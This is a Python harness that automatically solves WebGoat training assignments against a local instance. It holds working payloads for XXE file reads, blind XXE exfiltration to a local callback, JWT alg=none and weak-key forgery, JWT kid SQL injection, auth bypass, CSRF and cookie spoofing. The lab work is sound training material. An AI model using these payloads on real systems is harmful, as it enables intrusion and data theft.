#!/usr/bin/env python3
"""Run the WebGoat 2025.3 assignments that are safe under the lab red line.

This is a lab harness, not a scanner: every attempt is the published assignment
request against the local WebGoat instance.  It refuses to send the known
deserialization command-execution payload and the known XStream command payload.
It also does not drop the access_log table.

The harness writes sanitized evidence under ``labs/webgoat/evidence/`` (ignored
by git); cookies, passwords, bearer tokens and reset links are never written.
Run it on the Kali host where WebGoat listens on 127.0.0.1:8080:

    python3 labs/webgoat/solve_webgoat.py --list
    python3 labs/webgoat/solve_webgoat.py
    python3 labs/webgoat/solve_webgoat.py --only jwt

The login password is read from WEBGOAT_PASSWORD or from the local lab file
/home/kali/webgoat/credentials.txt; it is never printed.
"""

from __future__ import annotations

import argparse
import base64
import hashlib
import hmac
import html
import http.client
import json
import os
import re
import secrets
import socket
import ssl
import threading
import time
import urllib.parse
import zipfile
from dataclasses import dataclass, field
from datetime import datetime, timezone
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from pathlib import Path
from typing import Any, Callable, Iterable

ROOT = Path(__file__).resolve().parent
EVIDENCE_DIR = ROOT / "evidence"
DEFAULT_PASSWORD_FILE = Path("/home/kali/webgoat/credentials.txt")
HOST = "127.0.0.1"
PORT = 8080
BASE = f"http://{HOST}:{PORT}/WebGoat"

SENSITIVE_KEYS = {
    "password",
    "password_login",
    "password_reg",
    "matchingpassword",
    "answer_pwd",
    "answer_pwd1",
    "answer_pwd2",
    "token",
    "access_token",
    "refresh_token",
    "flag",
    "confirmflagval",
    "uniquecode",
    "secret",
    "authorization",
    "cookie",
    "set-cookie",
}


def _b64u(data: bytes) -> str:
    return base64.urlsafe_b64encode(data).rstrip(b"=").decode("ascii")


def _b64u_json(value: Any) -> str:
    return _b64u(json.dumps(value, separators=(",", ":"), sort_keys=False).encode())


def _sha256(value: str) -> str:
    return hashlib.sha256(value.encode("utf-8")).hexdigest()


def _token_summary(token: str) -> dict[str, Any]:
    parts = token.split(".")
    summary: dict[str, Any] = {
        "sha256": _sha256(token),
        "length": len(token),
        "segments": len(parts),
    }
    if len(parts) >= 2:
        for label, segment in (("header", parts[0]), ("claims", parts[1])):
            try:
                padded = segment + "=" * (-len(segment) % 4)
                summary[label] = json.loads(base64.urlsafe_b64decode(padded))
            except Exception:
                summary[label] = "<not-json>"
    summary["signature_len"] = len(parts[2]) if len(parts) == 3 else None
    return summary


def _redact_value(key: str, value: Any) -> Any:
    if key.lower() in SENSITIVE_KEYS:
        text = str(value)
        if key.lower() == "token" and text.count(".") == 2:
            return _token_summary(text)
        return {"redacted": True, "sha256": _sha256(text), "length": len(text)}
    if isinstance(value, dict):
        return {k: _redact_value(k, v) for k, v in value.items()}
    if isinstance(value, list):
        return [_redact_value(key, v) for v in value]
    return value


def _safe_form(body: str) -> Any:
    try:
        pairs = urllib.parse.parse_qsl(body, keep_blank_values=True)
    except Exception:
        return {"raw_sha256": _sha256(body), "length": len(body)}
    return {k: _redact_value(k, v) for k, v in pairs}


def _safe_json(value: Any) -> Any:
    if isinstance(value, dict):
        return {k: _redact_value(k, v) for k, v in value.items()}
    if isinstance(value, list):
        return [_safe_json(v) for v in value]
    return value


def _safe_headers(headers: dict[str, str]) -> dict[str, str]:
    result: dict[str, str] = {}
    for key, value in headers.items():
        lower = key.lower()
        if lower in ("cookie", "set-cookie"):
            result[key] = "<redacted>"
        elif lower == "authorization":
            result[key] = _redact_value("authorization", value)
        else:
            result[key] = value[:500]
    return result


def _quote_path(path: str) -> str:
    # Keep the query delimiters and already-encoded values intact.
    return urllib.parse.quote(path, safe="/?&=:+,%._-~!$'()*;[]@")


class Resp:
    def __init__(
        self,
        status: int,
        headers: list[tuple[str, str]],
        data: bytes,
        url: str,
        request_log: dict[str, Any],
    ) -> None:
        self.status = status
        self.headers_list = headers
        self.headers: dict[str, str] = {}
        for key, value in headers:
            self.headers.setdefault(key.lower(), value)
        self.data = data
        try:
            self.text = data.decode("utf-8", "replace")
        except Exception:
            self.text = ""
        self.url = url
        self.request_log = request_log
        self.json: Any = None
        if "json" in self.headers.get("content-type", "").lower():
            try:
                self.json = json.loads(self.text)
            except Exception:
                self.json = None
        self.location = self.headers.get("location")

    @property
    def lesson_completed(self) -> bool:
        return bool(isinstance(self.json, dict) and self.json.get("lessonCompleted"))

    def __repr__(self) -> str:
        return f"<Resp {self.status} {self.url}>"


class Client:
    def __init__(self, host: str = HOST, port: int = PORT, label: str = "webgoat") -> None:
        self.host = host
        self.port = port
        self.label = label
        self.cookies: dict[str, str] = {}
        self.log: list[dict[str, Any]] = []

    def _cookie_header(self) -> str:
        return "; ".join(f"{k}={v}" for k, v in self.cookies.items() if v is not None)

    def _update_cookies(self, headers: list[tuple[str, str]]) -> None:
        for key, value in headers:
            if key.lower() != "set-cookie":
                continue
            pair = value.split(";", 1)[0]
            if "=" not in pair:
                continue
            name, cookie_value = pair.split("=", 1)
            name = name.strip()
            if cookie_value == "":
                self.cookies.pop(name, None)
            else:
                self.cookies[name] = cookie_value

    def request(
        self,
        method: str,
        path: str,
        body: bytes | str | None = None,
        headers: dict[str, str] | None = None,
        content_type: str | None = None,
        follow: bool = False,
        record_body: bool = True,
        record_response: bool = True,
    ) -> Resp:
        if path.startswith("http://") or path.startswith("https://"):
            parsed = urllib.parse.urlsplit(path)
            host, port, path = parsed.hostname or self.host, parsed.port or self.port, parsed.path
            if parsed.query:
                path = path + "?" + parsed.query
        if isinstance(body, str):
            body_bytes = body.encode("utf-8")
        else:
            body_bytes = body
        request_headers = {"Connection": "close"}
        if self.cookies and not any(k.lower() == "cookie" for k in (headers or {})):
            request_headers["Cookie"] = self._cookie_header()
        if headers:
            request_headers.update(headers)
        if content_type:
            request_headers["Content-Type"] = content_type

        url = f"{BASE}{path}" if self.host == HOST and self.port == PORT else f"http://{self.host}:{self.port}{path}"
        for _ in range(4):
            conn = http.client.HTTPConnection(self.host, self.port, timeout=20)
            try:
                conn.request(
                    method,
                    _quote_path(path),
                    body=body_bytes,
                    headers=request_headers,
                )
                raw = conn.getresponse()
                data = raw.read()
                status = raw.status
                response_headers = raw.getheaders()
            finally:
                conn.close()
            self._update_cookies(response_headers)
            response = Resp(status, response_headers, data, url, {})
            if not follow or status not in (301, 302, 303, 307, 308) or not response.location:
                break
            location = response.location
            parsed = urllib.parse.urlsplit(location)
            path = parsed.path + (("?" + parsed.query) if parsed.query else "")
            if status == 303:
                method, body_bytes = "GET", None
                request_headers.pop("Content-Type", None)
            body = body_bytes

        log: dict[str, Any] = {
            "method": method,
            "path": path,
            "url": url,
            "status": status,
            "response_headers": {
                key: value
                for key, value in (
                    (k, v)
                    for k, v in response.headers.items()
                    if k in ("content-type", "location", "content-length", "allow")
                )
            },
        }
        if record_body:
            lower_type = (request_headers.get("Content-Type") or "").lower()
            if body_bytes is None:
                log["body"] = None
            elif "application/x-www-form-urlencoded" in lower_type:
                log["body"] = _safe_form(body_bytes.decode("utf-8", "replace"))
            elif "application/json" in lower_type:
                try:
                    log["body"] = _safe_json(json.loads(body_bytes.decode("utf-8")))
                except Exception:
                    log["body"] = {"raw_sha256": _sha256(body_bytes.decode("utf-8", "replace"))}
            elif "application/xml" in lower_type or "text/xml" in lower_type:
                log["body"] = body_bytes.decode("utf-8", "replace")[:4000]
            elif "multipart/form-data" in lower_type:
                log["body"] = "<multipart redacted>"
            else:
                log["body"] = {
                    "raw_sha256": _sha256(body_bytes.decode("utf-8", "replace")),
                    "length": len(body_bytes),
                }
            log["request_headers"] = _safe_headers(request_headers)
        if record_response:
            if "application/json" in response.headers.get("content-type", "").lower() and response.json is not None:
                log["response_json"] = _safe_json(response.json)
            log["response_body"] = response.text[:3000]
        self.log.append(log)
        response.request_log = log
        return response

    def get(self, path: str, headers: dict[str, str] | None = None, **kwargs: Any) -> Resp:
        return self.request("GET", path, headers=headers, **kwargs)

    def post(
        self,
        path: str,
        data: dict[str, Any] | list[tuple[str, Any]] | None = None,
        headers: dict[str, str] | None = None,
        **kwargs: Any,
    ) -> Resp:
        body = urllib.parse.urlencode(data or {}, doseq=True)
        return self.request(
            "POST",
            path,
            body=body,
            headers=headers,
            content_type="application/x-www-form-urlencoded",
            **kwargs,
        )

    def post_json(
        self,
        path: str,
        data: Any,
        headers: dict[str, str] | None = None,
        **kwargs: Any,
    ) -> Resp:
        body = json.dumps(data)
        return self.request(
            "POST",
            path,
            body=body,
            headers=headers,
            content_type="application/json",
            **kwargs,
        )

    def raw(
        self,
        path: str,
        body: bytes | str,
        content_type: str,
        method: str = "POST",
        headers: dict[str, str] | None = None,
        **kwargs: Any,
    ) -> Resp:
        return self.request(method, path, body=body, headers=headers, content_type=content_type, **kwargs)

    def multipart(
        self,
        path: str,
        fields: dict[str, str],
        files: dict[str, tuple[str, bytes, str]],
        **kwargs: Any,
    ) -> Resp:
        boundary = "----udjat" + secrets.token_hex(12)
        chunks: list[bytes] = []
        for name, value in fields.items():
            chunks.append(f"--{boundary}\r\n".encode())
            chunks.append(f'Content-Disposition: form-data; name="{name}"\r\n\r\n'.encode())
            chunks.append(str(value).encode() + b"\r\n")
        for name, (filename, content, mime) in files.items():
            chunks.append(f"--{boundary}\r\n".encode())
            chunks.append(
                f'Content-Disposition: form-data; name="{name}"; filename="{filename}"\r\n'.encode()
            )
            chunks.append(f"Content-Type: {mime}\r\n\r\n".encode())
            chunks.append(content + b"\r\n")
        chunks.append(f"--{boundary}--\r\n".encode())
        body = b"".join(chunks)
        return self.request(
            "POST",
            path,
            body=body,
            content_type=f"multipart/form-data; boundary={boundary}",
            **kwargs,
        )


@dataclass
class Outcome:
    success: bool | None = None
    note: str = ""
    verdict: str = ""


@dataclass
class Attempt:
    name: str
    lesson: str
    assignment: str
    fn: Callable[[Client], Outcome | None]
    skip: str = ""


ATTEMPTS: list[Attempt] = []


def attempt(name: str, lesson: str, assignment: str, skip: str = ""):
    def deco(fn: Callable[[Client], Outcome | None]):
        ATTEMPTS.append(Attempt(name, lesson, assignment, fn, skip))
        return fn

    return deco


def login(password: str | None = None, client: Client | None = None, user: str = "udjatlab") -> Client:
    password = password or os.environ.get("WEBGOAT_PASSWORD")
    if not password:
        password = DEFAULT_PASSWORD_FILE.read_text(encoding="utf-8").strip()
    c = client or Client()
    r = c.post("/WebGoat/login", {"username": user, "password": password})
    if r.status not in (301, 302, 303):
        raise RuntimeError(f"WebGoat login failed with HTTP {r.status}")
    page = c.get("/WebGoat/start.mvc")
    if page.status != 200:
        raise RuntimeError(f"WebGoat start page failed with HTTP {page.status}")
    return c


def _any_completed(responses: Iterable[Resp]) -> bool:
    return any(r.lesson_completed for r in responses)


def _phone_home_number(c: Client) -> str | None:
    r = c.post(
        "/WebGoat/CrossSiteScripting/phone-home-xss",
        {"param1": "42", "param2": "24"},
        headers={"webgoat-requested-by": "dom-xss-vuln"},
    )
    match = re.search(r"phoneHome Response is\s*(-?\d+)", r.text)
    return match.group(1) if match else None


def _flag_from(responses: Iterable[Resp]) -> str | None:
    for r in responses:
        if not isinstance(r.json, dict):
            continue
        for key in ("flag", "feedbackArgs", "output"):
            value = r.json.get(key)
            if isinstance(value, str) and re.fullmatch(r"[0-9a-fA-F-]{8,}", value):
                return value
    return None


# ---------------------------------------------------------------------------
# General / client-side
# ---------------------------------------------------------------------------


@attempt("http-basics-person", "HttpBasics", "HttpBasicsLesson")
def http_basics_person(c: Client) -> Outcome:
    return Outcome(_any_completed([c.post("/WebGoat/HttpBasics/attack1", {"person": "udjat"})]))


@attempt("http-basics-quiz", "HttpBasics", "HttpBasicsQuiz")
def http_basics_quiz(c: Client) -> Outcome:
    return Outcome(
        _any_completed(
            [
                c.post(
                    "/WebGoat/HttpBasics/attack2",
                    {"answer": "POST", "magic_answer": "magic_num", "magic_num": "magic_num"},
                )
            ]
        )
    )


@attempt("http-proxies-intercept", "HttpProxies", "HttpBasicsInterceptRequest")
def http_proxies(c: Client) -> Outcome:
    return Outcome(
        _any_completed(
            [
                c.get(
                    "/WebGoat/HttpProxies/intercept-request"
                    "?changeMe=Requests+are+tampered+easily",
                    headers={"x-request-intercepted": "true"},
                )
            ]
        )
    )


@attempt("chrome-devtools-network", "ChromeDevTools", "NetworkLesson")
def chrome_devtools(c: Client) -> Outcome:
    return Outcome(
        _any_completed(
            [c.post("/WebGoat/ChromeDevTools/network", {"network_num": "123456", "number": "123456"})]
        )
    )


@attempt("chrome-devtools-dummy", "ChromeDevTools", "NetworkDummy")
def chrome_dummy(c: Client) -> Outcome:
    number = _phone_home_number(c)
    if number is None:
        return Outcome(False, note="DOM phone-home did not return randValue")
    return Outcome(
        _any_completed([c.post("/WebGoat/ChromeDevTools/dummy", {"successMessage": number})]),
        note="random value taken from the DOM XSS session, not guessed",
    )


@attempt("auth-bypass", "AuthBypass", "VerifyAccount")
def auth_bypass(c: Client) -> Outcome:
    # The verifier only rejects a known question when that key is present; an
    # extra unknown question keeps size()==2 while skipping the second check.
    return Outcome(
        _any_completed(
            [
                c.post(
                    "/WebGoat/auth-bypass/verify-account",
                    {
                        "userId": "1223445",
                        "verifyMethod": "secQuestion",
                        "secQuestion0": "Dr. Watson",
                        "secQuestionX": "udjat",
                    },
                )
            ]
        ),
        note="extra secQuestion key bypasses the absent-question check",
    )


@attempt("cia-quiz", "CIA", "CIAQuiz")
def cia_quiz(c: Client) -> Outcome:
    return Outcome(
        _any_completed(
            [
                c.post(
                    "/WebGoat/cia/quiz",
                    {
                        "question_0_solution": "Solution 3",
                        "question_1_solution": "Solution 1",
                        "question_2_solution": "Solution 4",
                        "question_3_solution": "Solution 2",
                    },
                )
            ]
        )
    )


@attempt("lesson-template", "LessonTemplate", "SampleAttack")
def lesson_template(c: Client) -> Outcome:
    return Outcome(
        _any_completed(
            [
                c.post(
                    "/WebGoat/lesson-template/sample-attack",
                    {"param1": "secr37Value", "param2": "udjat"},
                )
            ]
        )
    )


@attempt("client-side-salary", "ClientSideFiltering", "ClientSideFilteringFreeAssignment")
def client_side_salary(c: Client) -> Outcome:
    return Outcome(
        _any_completed([c.post("/WebGoat/clientSideFiltering/attack1", {"answer": "450000"})])
    )


@attempt("client-side-coupon", "ClientSideFiltering", "ClientSideFilteringAssignment")
def client_side_coupon(c: Client) -> Outcome:
    return Outcome(
        _any_completed(
            [c.post("/WebGoat/clientSideFiltering/getItForFree", {"checkoutCode": "get_it_for_free"})]
        )
    )


@attempt("bypass-frontend-validation", "BypassRestrictions", "BypassRestrictionsFrontendValidation")
def bypass_frontend(c: Client) -> Outcome:
    return Outcome(
        _any_completed(
            [
                c.post(
                    "/WebGoat/BypassRestrictions/frontendValidation",
                    {
                        "field1": "abcd",
                        "field2": "1234",
                        "field3": "abc $ABC 123",
                        "field4": "ten",
                        "field5": "01101AA",
                        "field6": "90201 1111AA",
                        "field7": "301-604-4882$$",
                        "error": "0",
                    },
                )
            ]
        )
    )


@attempt("bypass-field-restrictions", "BypassRestrictions", "BypassRestrictionsFieldRestrictions")
def bypass_fields(c: Client) -> Outcome:
    return Outcome(
        _any_completed(
            [
                c.post(
                    "/WebGoat/BypassRestrictions/FieldRestrictions",
                    {
                        "select": "option3",
                        "radio": "option3",
                        "checkbox": "other",
                        "shortInput": "abcdef",
                        "readOnlyInput": "other",
                    },
                )
            ]
        )
    )


@attempt("html-tampering", "HtmlTampering", "HtmlTamperingTask")
def html_tampering(c: Client) -> Outcome:
    return Outcome(_any_completed([c.post("/WebGoat/HtmlTampering/task", {"QTY": "1", "Total": "0"})]))


@attempt("log-spoofing", "LogSpoofing", "LogSpoofingTask")
def log_spoofing(c: Client) -> Outcome:
    return Outcome(
        _any_completed(
            [
                c.post(
                    "/WebGoat/LogSpoofing/log-spoofing",
                    {"username": "udjat\nadmin", "password": "irrelevant"},
                )
            ]
        )
    )


@attempt("log-bleeding", "LogSpoofing", "LogBleedingTask")
def log_bleeding(c: Client) -> Outcome:
    log_path = Path("/home/kali/webgoat/webgoat.log")
    if not log_path.exists():
        return Outcome(False, note="WebGoat log file not found")
    try:
        matches = re.findall(
            r"Password for admin:\s*([A-Za-z0-9+/=]+)",
            log_path.read_text(encoding="utf-8", errors="replace"),
        )
        if not matches:
            return Outcome(False, note="log-bleeding password line not found")
        password = base64.b64decode(matches[-1]).decode("utf-8")
    except Exception as exc:
        return Outcome(False, note=f"could not decode logged password: {type(exc).__name__}")
    return Outcome(
        _any_completed(
            [c.post("/WebGoat/LogSpoofing/log-bleeding", {"username": "Admin", "password": password})]
        ),
        note="credential recovered from the local WebGoat log; value redacted from evidence",
    )


@attempt("insecure-login", "InsecureLogin", "InsecureLoginTask")
def insecure_login(c: Client) -> Outcome:
    return Outcome(
        _any_completed(
            [
                c.post(
                    "/WebGoat/InsecureLogin/task",
                    {"username": "CaptainJack", "password": "BlackPearl"},
                )
            ]
        )
    )


@attempt("secure-passwords", "SecurePasswords", "SecurePasswordsAssignment")
def secure_passwords(c: Client) -> Outcome:
    return Outcome(
        _any_completed(
            [
                c.post(
                    "/WebGoat/SecurePasswords/assignment",
                    {"password": "Correct-Horse-Battery-Staple-2026!"},
                )
            ]
        )
    )


@attempt(
    "hijack-session",
    "HijackSession",
    "HijackSessionAssignment",
    skip=(
        "source bug: authorizedUserAutoLogin() marks a different Authentication object "
        "authenticated and adds its id to sessions, then returns the original unauthenticated "
        "object; the returned cookie is never in sessions, so normal login cannot succeed"
    ),
)
def hijack_session(c: Client) -> Outcome:
    return Outcome(False, note="unreachable success branch; 30 live attempts all failed")


@attempt("spoof-cookie", "SpoofCookie", "SpoofCookieAssignment")
def spoof_cookie(c: Client) -> Outcome:
    cookie = "NjI2MTcwNGI3YTQxNGE1OTU2NzQ2ZDZmNzQ="
    return Outcome(
        _any_completed(
            [
                c.post(
                    "/WebGoat/SpoofCookie/login",
                    {"username": "", "password": ""},
                    headers={"Cookie": c._cookie_header() + f"; spoof_auth={cookie}"},
                )
            ]
        )
    )


# ---------------------------------------------------------------------------
# CSRF
# ---------------------------------------------------------------------------


@attempt("csrf-get-flag", "CSRF", "CSRFGetFlag+CSRFConfirmFlag1")
def csrf_get_flag(c: Client) -> Outcome:
    r = c.post("/WebGoat/csrf/basic-get-flag", {"csrf": "true"})
    flag = r.json.get("flag") if isinstance(r.json, dict) else None
    if flag is None:
        return Outcome(False, note="flag was not returned")
    confirm = c.post("/WebGoat/csrf/confirm-flag-1", {"confirmFlagVal": str(flag)})
    return Outcome(_any_completed([confirm]))


@attempt("csrf-review", "CSRF", "ForgedReviews")
def csrf_review(c: Client) -> Outcome:
    return Outcome(
        _any_completed(
            [
                c.post(
                    "/WebGoat/csrf/review",
                    {
                        "reviewText": "udjat review",
                        "stars": "5",
                        "validateReq": "2aa14227b9a13d0bede0388a7fba9aa9",
                    },
                    headers={"Referer": "http://udjat.invalid/"},
                )
            ]
        )
    )


@attempt("csrf-feedback", "CSRF", "CSRFFeedback")
def csrf_feedback(c: Client) -> Outcome:
    body = '{"name":"Udjat","email":"udjat@example.invalid","subject":"test","message":"csrf"}'
    r = c.raw(
        "/WebGoat/csrf/feedback/message",
        body,
        "text/plain",
        headers={"Referer": "http://udjat.invalid/"},
    )
    if r.lesson_completed:
        return Outcome(True, note="text/plain JSON feedback accepted (flag in response)")
    return Outcome(False, note="feedback endpoint did not complete")


@attempt("csrf-login", "CSRF", "CSRFLogin")
def csrf_login(c: Client) -> Outcome:
    password = "csrfpass1"
    username = "csrf" + secrets.token_hex(5)
    other = Client()
    try:
        # Registration is only reachable unauthenticated; it also logs in the new user.
        reg = other.post(
            "/WebGoat/register.mvc",
            {
                "username": username,
                "password": password,
                "matchingPassword": password,
                "agree": "agree",
            },
        )
        if reg.status not in (301, 302, 303):
            return Outcome(False, note=f"could not register csrf user ({reg.status})")
        result = other.post("/WebGoat/csrf/login", {})
        if result.lesson_completed:
            return Outcome(True, note=f"registered lab user {username} (password redacted)")
        return Outcome(False, note=f"registered {username}, but csrf/login did not complete")
    finally:
        # Every request this attempt made belongs in its evidence, including a
        # failed registration. The early return used to skip this merge, so a
        # failed CSRF login was written as `failed` with `requests: []` — an
        # attempt that cannot be told apart from one that never ran. `finally`
        # covers the failure path and an exception, and the success path merges
        # exactly once because no other branch extends the log.
        c.log.extend(other.log)


# ---------------------------------------------------------------------------
# XXE
# ---------------------------------------------------------------------------


class _CallbackHandler(BaseHTTPRequestHandler):
    server_version = "UdjatCallback/1.0"

    def log_message(self, fmt: str, *args: Any) -> None:
        return

    def do_GET(self) -> None:  # noqa: N802
        path = urllib.parse.urlsplit(self.path)
        self.server.hits.append(self.path)  # type: ignore[attr-defined]
        body = self.server.payloads.get(path.path)  # type: ignore[attr-defined]
        if body is None:
            body = b"ok"
        self.send_response(200)
        if path.path.endswith(".dtd"):
            content_type = "application/xml"
        elif path.path.endswith("jwks"):
            content_type = "application/json"
        else:
            content_type = "text/plain"
        self.send_header("Content-Type", content_type)
        self.send_header("Content-Length", str(len(body)))
        self.end_headers()
        self.wfile.write(body)

    def do_POST(self) -> None:  # noqa: N802
        self.do_GET()


class CallbackServer:
    def __init__(self) -> None:
        self.httpd = ThreadingHTTPServer(("127.0.0.1", 0), _CallbackHandler)
        self.httpd.hits = []  # type: ignore[attr-defined]
        self.httpd.payloads = {}  # type: ignore[attr-defined]
        self.thread = threading.Thread(target=self.httpd.serve_forever, daemon=True)

    @property
    def port(self) -> int:
        return int(self.httpd.server_address[1])

    @property
    def hits(self) -> list[str]:
        return self.httpd.hits  # type: ignore[attr-defined]

    def serve(self, path: str, body: str | bytes) -> None:
        self.httpd.payloads[path] = body.encode() if isinstance(body, str) else body  # type: ignore[attr-defined]

    def __enter__(self) -> "CallbackServer":
        self.thread.start()
        return self

    def __exit__(self, *exc: Any) -> None:
        self.httpd.shutdown()
        self.httpd.server_close()
        self.thread.join(timeout=3)


def _find_xxe_secret() -> Path | None:
    candidates = [
        Path.home() / ".webgoat-2025.3" / "XXE" / "udjatlab" / "secret.txt",
        Path.home() / ".webgoat" / "XXE" / "udjatlab" / "secret.txt",
    ]
    for candidate in candidates:
        if candidate.exists():
            return candidate
    return None


@attempt("xxe-simple", "XXE", "SimpleXXE")
def xxe_simple(c: Client) -> Outcome:
    payload = (
        '<?xml version="1.0" standalone="yes" ?>'
        '<!DOCTYPE user [<!ENTITY root SYSTEM "file:///"> ]>'
        "<comment><text>&root;</text></comment>"
    )
    return Outcome(
        _any_completed([c.raw("/WebGoat/xxe/simple", payload, "application/xml")])
    )


@attempt("xxe-content-type", "XXE", "ContentTypeAssignment")
def xxe_content_type(c: Client) -> Outcome:
    payload = (
        '<?xml version="1.0" standalone="yes" ?>'
        '<!DOCTYPE user [<!ENTITY root SYSTEM "file:///"> ]>'
        "<comment><text>&root;</text></comment>"
    )
    return Outcome(
        _any_completed([c.raw("/WebGoat/xxe/content-type", payload, "application/xml")])
    )


@attempt("xxe-blind", "XXE", "BlindSendFileAssignment")
def xxe_blind(c: Client) -> Outcome:
    secret_path = _find_xxe_secret()
    if secret_path is None:
        return Outcome(False, note="WebGoat XXE secret.txt not found on this host")
    try:
        secret = secret_path.read_text(encoding="utf-8").strip()
    except Exception as exc:
        return Outcome(False, note=f"could not read lab secret: {exc}")
    with CallbackServer() as cb:
        dtd = (
            '<?xml version="1.0" encoding="UTF-8"?>\n'
            f'<!ENTITY % file SYSTEM "file://{secret_path}">\n'
            '<!ENTITY % all "<!ENTITY send SYSTEM \'http://127.0.0.1:'
            f'{cb.port}/landing?text=%file;\'>">\n'
            "%all;"
        )
        cb.serve("/files/udjat.dtd", dtd)
        xml = (
            '<?xml version="1.0"?>'
            '<!DOCTYPE comment ['
            f'<!ENTITY % remote SYSTEM "http://127.0.0.1:{cb.port}/files/udjat.dtd">'
            "%remote;"
            "]>"
            "<comment><text>udjat&send;</text></comment>"
        )
        first = c.raw("/WebGoat/xxe/blind", xml, "application/xml")
        landing = [hit for hit in cb.hits if "/landing" in hit]
        if not landing:
            return Outcome(False, note="local callback did not receive the DTD exfiltration")
        query = urllib.parse.parse_qs(urllib.parse.urlsplit(landing[-1]).query)
        text = (query.get("text") or [""])[0]
        if not text:
            return Outcome(False, note="callback had no text parameter")
        second = c.raw(
            "/WebGoat/xxe/blind",
            f"<comment><text>{html.escape(text)}</text></comment>",
            "application/xml",
        )
        return Outcome(_any_completed([second]), note="local DTD callback only")


# ---------------------------------------------------------------------------
# SSRF
# ---------------------------------------------------------------------------


@attempt("ssrf-task1", "SSRF", "SSRFTask1")
def ssrf_task1(c: Client) -> Outcome:
    return Outcome(_any_completed([c.post("/WebGoat/SSRF/task1", {"url": "images/jerry.png"})]))


@attempt(
    "ssrf-task2",
    "SSRF",
    "SSRFTask2",
    skip=(
        "endpoint regex only accepts http://ifconfig.pro; a local callback is not possible "
        "without changing WebGoat source or DNS; external egress is intentionally not used"
    ),
)
def ssrf_task2(c: Client) -> Outcome:
    return Outcome(False, note="skipped by red-line/local-callback policy")


# ---------------------------------------------------------------------------
# JWT
# ---------------------------------------------------------------------------


@attempt("jwt-decode", "JWT", "JWTDecodeEndpoint")
def jwt_decode(c: Client) -> Outcome:
    return Outcome(_any_completed([c.post("/WebGoat/JWT/decode", {"jwt-encode-user": "user"})]))


@attempt("jwt-votes", "JWT", "JWTVotesEndpoint")
def jwt_votes(c: Client) -> Outcome:
    header = {"alg": "none"}
    claims = {"admin": "true", "user": "Tom"}
    unsigned = f"{_b64u_json(header)}.{_b64u_json(claims)}."
    cookie = c._cookie_header() + f"; access_token={unsigned}"
    r = c.post("/WebGoat/JWT/votings", {}, headers={"Cookie": cookie})
    if r.lesson_completed:
        return Outcome(True, note="alg=none token accepted")
    # Fallback: the lesson's HS512 key is Base64("victory"), so raw "victory".
    signed = _jwt_hs(header | {"alg": "HS512"}, claims, b"victory", "sha512")
    r2 = c.post(
        "/WebGoat/JWT/votings",
        {},
        headers={"Cookie": c._cookie_header() + f"; access_token={signed}"},
    )
    return Outcome(_any_completed([r2]), note="tried alg=none and HS512 fallback")


@attempt("jwt-quiz", "JWT", "JWTQuiz")
def jwt_quiz(c: Client) -> Outcome:
    return Outcome(
        _any_completed(
            [
                c.post(
                    "/WebGoat/JWT/quiz",
                    {"question_0_solution": "Solution 1", "question_1_solution": "Solution 2"},
                )
            ]
        )
    )


@attempt("jwt-secret", "JWT", "JWTSecretKeyEndpoint")
def jwt_secret(c: Client) -> Outcome:
    now = int(time.time())
    claims = {
        "iss": "WebGoat Token Builder",
        "iat": now,
        "exp": now + 120,
        "aud": "webgoat.org",
        "sub": "tom@webgoat.org",
        "username": "WebGoat",
        "Email": "tom@webgoat.org",
        "Role": ["Manager", "Project Administrator"],
    }
    responses: list[Resp] = []
    for word in ("victory", "business", "available", "shipping", "washington"):
        token = _jwt_hs({"alg": "HS256"}, claims, word.encode(), "sha256")
        r = c.post("/WebGoat/JWT/secret", {"token": token})
        responses.append(r)
        if r.lesson_completed:
            return Outcome(True, note=f"base64 key candidate {word!r} accepted")
    return Outcome(_any_completed(responses), note="all five published key candidates rejected")


@attempt("jwt-refresh-none", "JWT", "JWTRefreshEndpoint")
def jwt_refresh(c: Client) -> Outcome:
    token = f"{_b64u_json({'alg': 'none'})}.{_b64u_json({'admin': 'true', 'user': 'Tom'})}."
    return Outcome(
        _any_completed(
            [
                c.post(
                    "/WebGoat/JWT/refresh/checkout",
                    {},
                    headers={"Authorization": f"Bearer {token}"},
                )
            ]
        ),
        note="alg=none checkout path",
    )


@attempt("jwt-jku", "JWT", "JWTHeaderJKUEndpoint")
def jwt_jku(c: Client) -> Outcome:
    try:
        from cryptography.hazmat.primitives import hashes, serialization
        from cryptography.hazmat.primitives.asymmetric import padding, rsa
    except Exception as exc:
        return Outcome(False, note=f"cryptography unavailable: {exc}")
    key = rsa.generate_private_key(public_exponent=65537, key_size=2048)
    nums = key.public_key().public_numbers()
    n_bytes = nums.n.to_bytes((nums.n.bit_length() + 7) // 8, "big")
    e_bytes = nums.e.to_bytes((nums.e.bit_length() + 7) // 8, "big")
    with CallbackServer() as cb:
        jwks = {
            "keys": [
                {
                    "kty": "RSA",
                    "kid": "udjat",
                    "use": "sig",
                    "alg": "RS256",
                    "n": _b64u(n_bytes),
                    "e": _b64u(e_bytes),
                }
            ]
        }
        cb.serve("/files/jwks", json.dumps(jwks))
        header = {
            "alg": "RS256",
            "typ": "JWT",
            "kid": "udjat",
            "jku": f"http://127.0.0.1:{cb.port}/files/jwks",
        }
        signing_input = f"{_b64u_json(header)}.{_b64u_json({'username': 'Tom'})}"
        signature = key.sign(signing_input.encode(), padding.PKCS1v15(), hashes.SHA256())
        token = f"{signing_input}.{_b64u(signature)}"
        r = c.post("/WebGoat/JWT/jku/delete", {"token": token})
        return Outcome(_any_completed([r]), note="JWKS served only on 127.0.0.1 callback")


@attempt("jwt-kid-sqli", "JWT", "JWTHeaderKIDEndpoint")
def jwt_kid(c: Client) -> Outcome:
    # Read-only UNION selects a key already provisioned by the lesson migration.
    # JJWT's String-key overload Base64-decodes the selected value before HMAC.
    kid = "hacked' UNION select 'qwertyqwerty1234' from jwt_keys --"
    header = {"alg": "HS512", "kid": kid}
    claims = {"username": "Tom", "iat": int(time.time())}
    key = base64.b64decode("qwertyqwerty1234")
    token = _jwt_hs(header, claims, key, "sha512")
    r = c.post("/WebGoat/JWT/kid/delete", {"token": token})
    return Outcome(
        _any_completed([r]),
        note="kid UNION selected the provisioned qwertyqwerty1234 key; username Tom",
    )


def _jwt_hs(header: dict[str, Any], claims: dict[str, Any], key: bytes, digest: str) -> str:
    signing_input = f"{_b64u_json(header)}.{_b64u_json(claims)}"
    if digest == "sha512":
        sig = hmac.new(key, signing_input.encode(), hashlib.sha512).digest()
    else:
        sig = hmac.new(key, signing_input.encode(), hashlib.sha256).digest()
    return f"{signing_input}.{_b64u(sig)}"


# ---------------------------------------------------------------------------
